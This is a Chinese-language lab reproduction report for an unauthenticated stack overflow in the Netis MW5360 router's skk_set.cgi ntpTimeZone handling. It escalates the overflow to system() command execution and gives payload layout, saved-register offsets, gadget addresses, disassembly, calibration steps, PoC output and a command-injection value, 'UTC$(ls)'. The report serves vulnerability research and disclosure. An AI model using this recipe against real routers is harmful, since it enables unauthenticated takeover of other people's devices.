# VULN-mw5360-72-rce-loopsettbl-ntptimezone —— Netis MW5360 V1.0.1.7563 skk_set.cgi time_set/ntpTimeZone type16 Base64decode 栈溢出到可控 $ra → system() 命令执行（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：Netis Systems MW5360 4G LTE Router，固件 V1.0.1.7563（镜像 digest：
  `sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`）
- 漏洞组件：`/bin/netis.cgi`（MIPS32-LE，基址 0x400000）→ `/cgi-bin/skk_set.cgi` →
  `skk_set` 0x419790 → `loop_set` 0x4193b4 → `CGI_SET_FUNC_MAP` 0x43b2a0 的
  `time_set` 表项（0x43b6c4）→ `setTblList` 0x41653c → `loop_setTbl` 0x41552c
  （table = `mib_table` 0x43d5d8，record = `pMib`，即 SysV 共享 MIB，运行期映射在
  0x2b480000）的 type 16 分支 0x416020 → `Base64decode`（PLT 0x42a370）写
  `$fp+0x40` 的 0x100 字节栈缓冲，无长度参数 → `strcpy`（PLT 0x429a50）把该缓冲
  拷进 `pMib + 0x11f0`（`ntpTimeZone` 记录 +0x30 的 MIB offset）
- 类型：未认证栈缓冲区溢出（CWE-121）→ 覆写已保存的 `$ra`/`$fp` 为攻击者选定的
  32 位值 → 控制流劫持 → `jal system@plt`（0x429ca0）执行攻击者命令（CWE-94）。
  这是 **VULN-mw5360-41** 的同一条溢出（`loop_setTbl` type 16 分支，原条目只证
  崩溃 7.5），本轮把它从「只到崩溃」推进到「可控 `$ra`/`$fp` → 命令执行」；
  VULN-41 的条目和结论没有改动。它也不是 VULN-mw5360-80（同字段 `ntpTimeZone`
  但走的是 MIB 字符串命令注入：cscripts `time.sh call_time` 把 `UTC$(ls)` 写进
  `/etc/TZ`）；本条是内存破坏后经 gadget 调 `system()`，入口字段相同但机制、
  sink、危害链不同。
- 触发：未认证 `POST /cgi-bin/skk_set.cgi`，
  `mode_name=skk_set&time_set=1&app=sys_time&wl_link=0&ntpEnabled=1&
  ntpTimeZone=base64(407 字节 payload)&CountryStr=RU`
  （**不发 `ntpServIp`**，见 §5.3）。payload 的 B+0x190 写 saved `$fp`，
  B+0x194 起 3 字节写 saved `$ra`（第 4 字节由 Base64decode 的 NUL 补齐），
  payload 开头放命令字符串；B = `$fp+0x40`（解码缓冲地址）。
- 可观察现象（对照 → 触发）：
  - 对照：`ntpTimeZone=base64("UTC+8")` → HTTP 200 body `["SUCCESS"]`，不写 marker 文件；
  - 校准：同形 payload（saved `$ra = 0x416534`（epilogue `jr $ra` 自循环）、
    saved `$fp = 0x11111111`）→ CGI 自旋；`docker exec` 读 `/proc/<pid>/mem`：
    8 MiB guest 栈里有签名（0x11111111 / 0x416534）→ B；同帧 `$fp+0x1e4` 的 a3
    参数槽 = pMib（0x2b480000）；共享 MIB 里找得到本次 MARK 负载 → MIB_OFF
    （0x11f0）。
  - 触发：解码 407 字节，saved `$fp = 0x2b481150`（= pMib+0x11f0−0xa0），
    saved `$ra = 0x410238`（`addiu $t8,$fp,0xa0; move $a0,$t8; jal system@plt`）→
    `system("echo <REPRO_NONCE> > /tmp/mw5360_v72_pwn; kill -9 $PPID")`；
    命令字符串不在栈上，而是同一条请求的 type 16 分支自己 `strcpy` 到共享
    MIB 的 0x2b4811f0，gadget 的 `$a0` 正指向那里。文件
    `/tmp/mw5360_v72_pwn` 内容 = 本次 `REPRO_NONCE`（PoC 用 `docker exec`
    在容器里读回比对）。
- 证据（本目录）：
  - `evidence/VULN-mw5360-72-rce-loopsettbl-ntptimezone.pcap` —— **92 帧**真实抓包，
    41192 字节，sha256 `fb7dbae3d8c83b73b16e4dccdf673ecc9a82cda340bc86a0160f9a842e2e03a1`
  - `poc/vuln-mw5360-72-rce-loopsettbl-ntptimezone.py` —— 可独立运行的 PoC，末行
    `REPRO_VERDICT: PASS ...`
  - 本报告

CVSS 3.1（按实测效果：未认证、网络可达，通过栈溢出控制 `$ra` 并调用 `system()`
执行任意命令）：`AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` = **9.8（Critical）**。
说明：本 lab 的 qemu-user guest 地址布局固定（无 ASLR），pMib 与 MIB offset
由一条同形校准请求读出（§5.4）；真机是否有 ASLR / 同一地址是否可预测未测，
若不可预测 AC 需另评（§7）。

## 2. 前置条件与边界

- 不需要任何 Cookie：`/cgi-bin/skk_set.cgi` 在出厂默认 MIB 态被
  `IGD_GetCgiHandler` 0x407900 放行（flags=1，默认 `login_flag=0`），
  `skk_get.cgi` 的 routerState 返回 `"login_flag":"0"`。
- 不需要非默认配置：容器出厂 MIB 即可；表单必须带 `time_set=1` 才会进入
  `setTblList` → `loop_setTbl`，且 `ntpTimeZone` 是该表里 type 16 的字段（见 §5.3）。
- **命令字符串的落点不是栈**：`loop_setTbl` 的 epilogue `addiu $sp,0x1d8` 后
  `$sp = 老 $fp + 0x1d8 = B + 0x198`，而解码缓冲里能放命令的位置（B+0x00..B+0x197）
  都在 `$sp` 之下——lab 实测把命令放 B+0xa0 时，`system()` 的栈帧会把字符串截断
  （shell 报 `can't create /tmp: Is a directory`，因为 `echo … > /tmp` 后面的
  字符被盖掉）。改用共享 MIB：同一请求的 type 16 分支在 `Base64decode` 之后
  立刻 `strcpy(pMib + 0x11f0, $fp+0x40)`，把 payload 原样拷进 SysV 共享内存；
  设 saved `$fp = pMib + 0x11f0 − 0xa0`，gadget 的 `a0 = $fp+0xa0` 正好指向该
  共享内存，`system()` 不再碰那块栈。
- **`ntpServIp` 不能一起发**：`ntpServIp` 记录在同一个 loop 里稍后会把
  `"1.1.1.1"`（8 字节 + NUL）`strcpy` 到 MIB 的相邻位置 0x2b4811f8，恰好
  覆盖命令字符串的第 8 字节起（实测校准 payload 在 MIB 里是 `MARKERMA` +
  `1.1.1.1` + `A…`）。省略 `ntpServIp` 后该记录不命中，命令完整。
- **NUL 终止子补齐 saved `$ra` 的最高字节**：payload 长度必须是 0x197（407）；
  `Base64decode` 写 407 字节后在 B+0x197 写 1 个 NUL，恰好是 saved `$ra`
  （B+0x194..B+0x197）的第 4 字节，于是 `$ra = 0x00410238`，而不用写 4 字节
  ——写 4 字节会把解码长度推到 0x198，越过去破坏 B+0x198 的 params 参数槽
  （`$fp+0x1d8`，loop 后续还要用），实测会让进程在解码后崩溃而到不了 epilogue。
- 需要知道 pMib 与 `ntpTimeZone` 的 MIB offset：line 3 里 lab 用「同形校准请求 +
  `docker exec` 读 `/proc/<pid>/mem`」量出——栈上签名得 B；B+0x1a4 的 arg
  slot 得 pMib；pMib 起的 0xb000 共享段里找 MARK 得 MIB_OFF。qemu-user 下
  两者都固定（pMib=0x2b480000，MIB_OFF=0x11f0），但 PoC 不硬编码，每次现读。
- 校准与利用两条请求必须**等长且同头**（body 都 637 字节；请求头都是
  `Content-Type` + `X-Repro-Nonce`，http.client 只另加 Host 与 Content-Length）。
  实测 B 随 nonce 长度改 0x10（15 字符 nonce B=0x2b2ab7c0，26 字符 B=0x2b2ab7b0），
  但**本条利用不依赖 B**（saved `$fp` 用共享内存地址、`$a0` 指向共享内存），
  校准只是拿 pMib 和 MIB_OFF 的观测手段。
- 校准用的自旋 CGI 被 kill 后，`/tmp/lock_all.lock` 会留下；后续任何
  skk_set.cgi 会直接返回 `["LOCK"]`。PoC 在发利用请求前用 `docker exec`
  删除这个锁文件（lab-only 清理，这个锁是本次校准请求自己留下的）。
- 判定不靠 HTTP 状态码：触发请求也是 HTTP 200、body 为空；判据是容器里
  `/tmp/mw5360_v72_pwn` 的内容 == `REPRO_NONCE`。
- 命令末尾带 `kill -9 $PPID`（busybox ash 提供 `$PPID`）：`system()` 返回后会落进
  外层函数 0x410248 起的循环，不杀 CGI 会让它自旋；这条命令让 CGI 在完成 echo
  后立即自尽，PoC 也验证了该 CGI 进程已不在。
- 边界：只在 Docker lab（qemu-mipsel-static 11.1.2）验证；未测真机；未测已登录态；
  未对其他溢出点做 RCE 利用。

## 3. 复现环境

- 镜像：`docker images` 自发现，tag `:1.0.1.7563`；digest
  `sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`
- 固件：厂商 MW5360 V1.0.1.7563，sha256
  `2dd2ebf0a577d1d196d2768bbb4f9a2ba6a52bacb23cef6e5729421996c2025f`
  （rootfs 原样入镜像；`/bin/netis.cgi` 是保留 argv[0] 的 host wrapper，实际执行
  未改动的 vendor `/bin/netis.cgi.mips`，MIPS32-LE/uClibc，qemu-mipsel-static 11.1.2）
- 容器：`docker run -itdP --name mw5360_w7c83 <镜像>`（只发布 80/tcp；
  本次抓包用 `0.0.0.0:56667->80/tcp`，由 `docker port` 现查）
- 观测：`docker exec <容器> /hostbin/busybox ...`（`/proc/<pid>/mem` 读栈与共享
  MIB、`cat /tmp/mw5360_v72_pwn` 读 marker）；PoC 用 `docker ps` 按端口反查容器名
- 抓包：宿主机 `lo0`，filter `tcp port 56667`；PoC 走 127.0.0.1 且禁用 HTTP 代理

## 4. 复现步骤（可重跑）

```bash
export KIT=/Users/xuan/SEC/yixuan_skills/vul/kit
export PATH=/Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563_build/work/bin:$PATH

# 0) 全新容器
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep -E 'netis-mw5360:1\.0\.1\.7563$' | head -1)
docker rm -f mw5360_w7c83 2>/dev/null
docker run -itdP --name mw5360_w7c83 "$IMG"
PORT=$(docker port mw5360_w7c83 80/tcp | sed 's/.*://')
# 等 GET /login.html 返回 200

# 1) 抓包 + 严格验证（本次 pcap 就是这样抓到的）
cd /Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563
bash $KIT/scripts/repro-verify.sh poc/vuln-mw5360-72-rce-loopsettbl-ntptimezone.py \
    --target http://127.0.0.1:$PORT --cve VULN-mw5360-72-rce-loopsettbl-ntptimezone \
    --iface lo0 --capture-port $PORT --max-secs 60 --json

# 2) 新容器 + 同一 nonce 回写 MANIFEST
docker rm -f mw5360_w7c85 2>/dev/null
docker run -itdP --name mw5360_w7c85 "$IMG"
PORT2=$(docker port mw5360_w7c85 80/tcp | sed 's/.*://')
bash $KIT/scripts/repro-verify.sh poc/vuln-mw5360-72-rce-loopsettbl-ntptimezone.py \
    --target http://127.0.0.1:$PORT2 --cve VULN-mw5360-72-rce-loopsettbl-ntptimezone \
    --nonce RV-22f4b3263907f3cf12eab152 --update-manifest
```

手工最小复现（校准 → 利用）：

```bash
# 校准：解码 407 字节，saved $ra=0x416534 (jr $ra 自循环)，saved $fp=0x11111111；
#       发后进程自旋 -> docker exec 读 /proc/<pid>/mem 找签名 -> 得 B；
#       同帧 B+0x1a4 的 arg slot 得 pMib；共享 MIB 里找 MARK 得 MIB_OFF
# 利用：payload 开头放命令；saved $fp = pMib+MIB_OFF-0xa0，saved $ra=0x410238
# 最后 docker exec mw5360_w7c83 /hostbin/busybox cat /tmp/mw5360_v72_pwn
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-mw5360-72-rce-loopsettbl-ntptimezone.pcap`；帧数 **92**；
  41192 字节；sha256 `fb7dbae3d8c83b73b16e4dccdf673ecc9a82cda340bc86a0160f9a842e2e03a1`
- nonce：`RV-22f4b3263907f3cf12eab152`（`MANIFEST.json` 的 `nonce`；PCAP 原始字节
  出现 **6** 次 = 本次 6 个 HTTP 请求的 `X-Repro-Nonce` 头，证明抓包来自这次运行）
- 抓包元数据：`evidence/MAP.tsv`（iface=lo0，filter=`tcp port 56667`，
  started 2026-12-18T21:42:09Z，stopped 2026-12-18T21:42:11Z）
- 逐流摘要（tshark `-d tcp.port==56667,http -Y http`）：

| frame | 内容 |
|---|---|
| 5 / 7 | `GET /login.html` → 200（5107 字节，boa 存活） |
| 17 / 35 | `GET /cgi-bin/skk_get.cgi?...app=routerState` → 200（`login_flag":"0"`） |
| 44 / 49 | `POST /cgi-bin/skk_set.cgi`（对照，Content-Length 101，`ntpTimeZone=base64("UTC+8")`）→ 200 `["SUCCESS"]` |
| 59 / 62 | `POST /cgi-bin/skk_set.cgi`（**校准**，Content-Length 637，saved $ra=0x416534）→ 200，body 空（自旋进程被 PoC kill） |
| 73 / 76 | `POST /cgi-bin/skk_set.cgi`（**利用**，Content-Length 637，saved $ra=0x410238）→ 200，body 空（含 `kill -9 $PPID` 自尽） |
| 85 / 87 | `GET /login.html` → 200（5107 字节，利用后 boa 仍活） |

  响应体（tshark `http.file_data`）：frame 49 = `5b2253554343455353225d`（`["SUCCESS"]`）；
  frame 62 / 76 为空；frame 7 / 87 = 5107 字节 login.html；frame 35 =
  `{"login_flag":"0","firstSetup":"0","model":"MW5360","vender":"RUSSIA",...}`。

### 5.2 PoC 输出（本次 nonce 的重跑，同等证据）

在全新容器 `mw5360_w7c84`（`0.0.0.0:56668->80/tcp`）上用同一 nonce 重跑：

```
target=127.0.0.1 port=56668 nonce=RV-22f4b3263907f3cf12eab152
[PASS] baseline: GET /login.html -> 200: HTTP 200
[PASS] unauthenticated context: skk_get routerState login_flag=0 (no Cookie sent): HTTP 200 login_flag=0
[PASS] lab: container publishing the port is found: mw5360_w7c84 (ok)
[PASS] baseline: marker file /tmp/mw5360_v72_pwn absent before the trigger: probe='ABSENT\n'
[PASS] control: POST skk_set.cgi time_set=1 ntpTimeZone=base64("UTC+8") -> 200 ["SUCCESS"]: HTTP 200 body='["SUCCESS"]'
[PASS] control: benign timezone leaves the marker file absent: probe='ABSENT\n'
[info] body length=637 (calibration == exploit)
[PASS] calibration: spinning skk_set.cgi stack contains the signature; B measured: B=0x2b2ab7b0 pid=62 pMib=0x2b480000
[PASS] calibration: shared MIB at pMib holds the ntpTimeZone strcpy payload (dest offset measured): pMib=0x2b480000 MIB_OFF=0x11f0
[info] /cgi-bin/skk_set.cgi response: HTTP 200 body=b''
[info] exploit body length=637 dest=0x2b4811f0 saved_fp=0x2b481150
[info] /cgi-bin/skk_set.cgi response: HTTP 200 body=b''
[PASS] exploit: controlled $ra -> gadget jal system -> marker file written: marker='RV-22f4b3263907f3cf12eab152' expected='RV-22f4b3263907f3cf12eab152'
[PASS] exploit: exploited skk_set.cgi process is gone (killed via $PPID): remaining=[]
[PASS] after exploit: boa still serving /login.html -> 200: HTTP 200
REPRO_VERDICT: PASS unauthenticated POST skk_set.cgi time_set=1 ntpTimeZone=base64(407B) overflowed loop_setTbl()'s 0x100 stack buffer at $fp+0x40; saved $ra/$fp overwritten ($ra=0x410238 gadget: addiu t8,fp,0xa0; move a0,t8; jal system@0x429ca0), saved $fp=0x2b481150 -> a0=0x2b4811f0 = pMib+0x11f0 where the same type-16 strcpy put the decoded payload; /tmp/mw5360_v72_pwn == REPRO_NONCE (B=0x2b2ab7b0, NUL at B+0x197 completes saved $ra)
```

### 5.3 静态依据（`netis.cgi.mips`，基址 0x400000，符号来自 .dynsym）

- `skk_set.cgi` → `skk_set` 0x419790 → `loop_set` 0x4193b4 遍历 `CGI_SET_FUNC_MAP`
  0x43b2a0（20 字节表项 `{name, w1, w2, w3, w4}`）；`time_set`（0x43b6c4）的
  w1 = `setTblList` 0x41653c → `loop_setTbl` 0x41552c，参数：
  a0 = form params，a1 = 0x43b6c4（表），a2 = `mib_table` 0x43d5d8，
  a3 = pMib（SysV 共享 MIB，运行期 0x2b480000）。
- `loop_setTbl` 0x41552c 帧 0x1d8：

```
0041552c  addiu $sp,$sp,-0x1d8
00415530  sw $ra,0x1d4($sp)
00415534  sw $fp,0x1d0($sp)
00415538  sw $s0,0x1cc($sp)
0041553c  move $fp,$sp
00415540  sw $a0,0x1d8($fp)    ; params
00415544  sw $a1,0x1dc($fp)
00415548  sw $a2,0x1e0($fp)    ; table 0x43d5d8
0041554c  sw $a3,0x1e4($fp)    ; pMib
00415550  addiu $v0,$fp,0x40
00415554  addiu $t8,$zero,0x100
00415564  jal 0x42a230 (memset) ; memset($fp+0x40, 0, 0x100)
...
00416020  addiu $t8,$fp,0x40          ; type 16 分支 (record +0x2c == 0x10)
00416024  move $a0,$t8
00416028  lw $a1,0x34($fp)
0041602c  jal 0x42a370 (Base64decode) ; dst = $fp+0x40，无长度参数
00416034  lw $t8,0x20($fp)             ; record index
00416038  sll $t8,$t8,2
0041603c  sll $v0,$t8,4
00416040  addu $t8,$t8,$v0              ; idx*68
00416044  lw $v0,0x1e0($fp)
00416048  addu $t8,$v0,$t8
0041604c  lw $t8,0x30($t8)             ; record +0x30 = MIB offset (0x11f0)
00416050  lw $v0,0x1e4($fp)
00416054  addu $v0,$v0,$t8             ; dest = pMib + 0x11f0
00416058  addiu $t8,$fp,0x40
0041605c  move $a0,$v0
00416060  move $a1,$t8
00416064  jal 0x429a50 (strcpy)        ; strcpy(pMib+0x11f0, $fp+0x40)
0041606c  j 0x4164e8                   ; 继续 loop
...
00416520  move $sp,$fp
00416524  lw $ra,0x1d4($sp)
00416528  lw $fp,0x1d0($sp)
0041652c  lw $s0,0x1cc($sp)
00416530  addiu $sp,$sp,0x1d8
00416534  jr $ra
```

- 运行期 `mib_table`（0x43d5d8，.bss，启动时构造）第 51 条记录 0x43e364 是
  `ntpTimeZone`：名字在 record+4 起内联存放，`record+0x2c = 0x10`（type 16），
  `record+0x30 = 0x11f0`（MIB offset）。`strcpy` 落点 = pMib + 0x11f0 =
  0x2b4811f0，与 VULN-41 报告里从 `skk_get routerState` 读到的
  `pingWdogIp`/`pingWdogEnable` 越界证据一致。
- 令 B = `$fp+0x40`（解码缓冲）。帧几何：
  - B+0x000..B+0x0ff = 0x100 字节缓冲；
  - B+0x18c = saved `$s0`（`$fp+0x1cc`）；
  - **B+0x190 = saved `$fp`（`$fp+0x1d0`）**；**B+0x194 = saved `$ra`（`$fp+0x1d4`）**；
  - B+0x198 = params 参数槽（`$fp+0x1d8`，必须保持完好）；
  - B+0x1a0 = table 参数槽（`$fp+0x1e0`，=0x43d5d8）；
  - B+0x1a4 = pMib 参数槽（`$fp+0x1e4`，=0x2b480000）。
  - `Base64decode` 写 N 个解码字节 + 1 个 NUL：N = 0x197 = 407 时 NUL 落在
    B+0x197 = saved `$ra` 的最高字节 → saved `$ra = 0x00 41 02 38`，而
    B+0x198 不被碰。若 N = 0x198，则 params 槽被写成 0，loop 后续
    `skk_get_http_value(params,…)` 解引用空指针直接崩（实测到不了 epilogue）。
  - epilogue 之后 `$sp = 老 $fp + 0x1d8 = B + 0x198`。因此 payload 里 B+0x00..B+0x197
    的内容全部在 `$sp` 之下；把命令放在 B+0xa0（VULN-70/71 的做法）会被
    `system()` 的栈帧截断（实测 shell 报 `can't create /tmp: Is a directory`）。
- gadget（netis.cgi 自己的 .text）：

```
00410238  addiu $t8,$fp,0xa0
0041023c  move  $a0,$t8
00410240  jal   0x429ca0        ; system@plt
```

  取 saved `$fp = 0x2b481150` = (pMib+0x11f0) − 0xa0 时，`$a0 = 0x2b4811f0`，
  即同一条请求的 type 16 分支刚 `strcpy` 过去的解码负载，负载开头就是命令字符串
  （尾部由 `strcpy` 的 NUL 收尾）。PLT：`system` 0x429ca0、`strcpy` 0x429a50、
  `Base64decode` 0x42a370、`memset` 0x42a230。
- `system()` 返回后会落进外层循环（0x410248 起），所以命令里带 `kill -9 $PPID`
  让 CGI 在 echo 后立即结束（实测“被利用的 CGI 已不在”）。
- 与既有条目的区别：
  - VULN-mw5360-41：同一条溢出，但只证崩溃（saved `$ra` 被 `0x41414141` 这类值
    写坏了，没控 `$fp`，没控 `$ra`，没到 system）；本条给出可控 `$ra`/`$fp`、
    NUL 补最高字节、共享 MIB 承载命令 —— 危害从 A:H 升到 C:H/I:H/A:H；
  - VULN-mw5360-80：同字段 `ntpTimeZone`，但走的是「MIB 字符串 → cscripts
    `time.sh call_time` 0x412ea0 把 `UTC$(…)` 写进 `/etc/TZ`」的命令注入
    （MIB oid 0x170），不涉及栈缓冲溢出，也不走 gadget；
  - VULN-mw5360-49 / 70 / 71：login.cgi password / QuickAfter ssid2g / rep_check
    ssid，分别不同的 handler、参数名、帧布局；本条入口是 `skk_set.cgi` 的
    `time_set=1`→`setTblList`→`loop_setTbl`，B=`$fp+0x40`、saved `$ra` 在
    B+0x194、命令放共享 MIB —— 帧布局、控制流目标与命令承载方式都不同。

### 5.4 地址校准的第一手观测（lab 辅助，不属抓包）

- qemu-user guest 栈映射：`2aaac000-2b2ac000 rw-p`（8 MiB），多次运行不变；
  SysV 共享 MIB 映射：`2b480000-2b48b000 rw-s … /SYSV…`（0xb000），亦不变。
- 校准请求后被自旋进程的栈里，8 字节签名（0x11111111 / 0x416534）位于
  B+0x190 → 得 B；同帧 B+0x1a4 的 a3 槽 = 0x2b480000（pMib）；
  从 pMib 读 0xb000 字节，MARK 出现在 0x11f0 → MIB_OFF=0x11f0。
- 26 字符 nonce 的 pcap 运行里 `B=0x2b2ab7b0`；15 字符 nonce 的手工测试里
  `B=0x2b2ab7c0`（差 0x10，`X-Repro-Nonce` 头长度参与栈布局）。本条利用
  不依赖 B，只依赖 pMib / MIB_OFF（均与栈无关）。
- 校准自旋后 kill 掉 CGI、删除 `/tmp/lock_all.lock`（校准请求留下的锁）再发利用请求。
- 共享 MIB 的观测：校准请求后该段 0x11f0 起是 MARK 负载；把 `ntpServIp=1.1.1.1`
  也带上时，0x11f8 起被 `1.1.1.1\0` 覆盖（`MARKERMA` + `1.1.1.1` + `AAAA…`），
  这就是 PoC 不带 `ntpServIp` 的原因。

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 基线 | `GET /login.html` | 200 | 200 |
| 未登录态 | `skk_get.cgi?...app=routerState` | `login_flag=0` | `login_flag=0` |
| 基线 | marker 文件 `/tmp/mw5360_v72_pwn` | 不存在 | ABSENT |
| 对照 | `time_set=1&ntpTimeZone=base64("UTC+8")` | 200 `["SUCCESS"]`，不写 marker | `["SUCCESS"]`，marker 仍 ABSENT |
| 校准 | 解码 407 字节，saved $ra=0x416534，$fp=0x11111111 | CGI 自旋，栈里签名可定位，得 B、pMib；MIB 里找到 MARK → MIB_OFF | B=0x2b2ab7b0，pMib=0x2b480000，MIB_OFF=0x11f0 |
| 触发 | 解码 407 字节，saved $ra=0x410238，$fp=pMib+0x11f0−0xa0，命令在负载开头 | `system()` 执行 echo+kill，marker=nonce | marker == `RV-22f4b3...` |
| 收尾 | 被利用的 CGI | 已被 `kill -9 $PPID` 结束 | remaining=[] |
| 服务存活 | 利用后 `GET /login.html` | 200 | 200（5107 字节） |

判定：同时满足「对照不触发 + 校准得 pMib/MIB_OFF + 利用后 marker == REPRO_NONCE +
CGI 退出 + boa 存活」→ PASS（repro-verify.sh 严格判读，PCAP 含本次 nonce）。

## 7. 没测 / 未成功的部分（如实边界）

- **真机未测**：只在 Docker lab（qemu-user 11.1.2）验证。真机栈地址 / 共享内存
  地址是否可预测（ASLR/内核版本）未知——本 lab 用 `/proc/<pid>/mem` 读栈和
  共享 MIB，qemu-user 布局固定；若真机 ASLR 打开且没有 leak，AC 不一定是 L
  （CVSS 9.8 的 `AC:L` 按 lab 实测）。
- **地址校准依赖 lab 观测通道**：`/proc/<pid>/mem`（docker exec）是 lab 辅助，
  真机没有；报告不声称真机可直接复现同一地址。
- **未测已登录态**（同路径在登录态下也走同一 handler，但未验证）。
- **payload 长度只测 0x197**（407 字节）；0x198（写穿 params 槽）实测会崩在
  epilogue 前，未继续摸索别的长度。
- **未对其余栈溢出点做 RCE**：VULN-06/22/30/38/47/48 等只证了崩溃或越界写，
  本轮没有再升级。
- **共享 MIB 地址与 MIB_OFF**来自运行期读取（每次由 PoC 校准）；`ntpTimeZone`
  record +0x30=0x11f0 与 VULN-41 的观测一致，但未静态还原 mib_table 的构造成本。
- CVSS 的 C/I 假设「任意命令以 CGI 身份执行」已实测（写文件内容=nonce）；未验证
  读任意数据/改配置等更高影响。

## 8. 参考

- 同固件既有条目：`REPORT-VULN-mw5360-41-stkof-settbl-ntptimezone.md`（同一
  `loop_setTbl` type 16 溢出，仅证崩溃）、`REPORT-VULN-mw5360-80-cmdinj-ntptimezone.md`
  （同字段的命令注入）、`REPORT-VULN-mw5360-70-rce-quickset-ssid2g.md`、
  `REPORT-VULN-mw5360-71-rce-wlbase-ssid.md`、
  `REPORT-VULN-mw5360-49-rce-login-stkof-system.md`（其他 RCE 条目）
- 静态工具：`agents/main_lead/dis2.py` 与 `netis.cgi.dis`
- 相关 PLT：`system` 0x429ca0、`strcpy` 0x429a50、`Base64decode` 0x42a370、
  `memset` 0x42a230（`agents/main_lead/plt_stubs.json`）
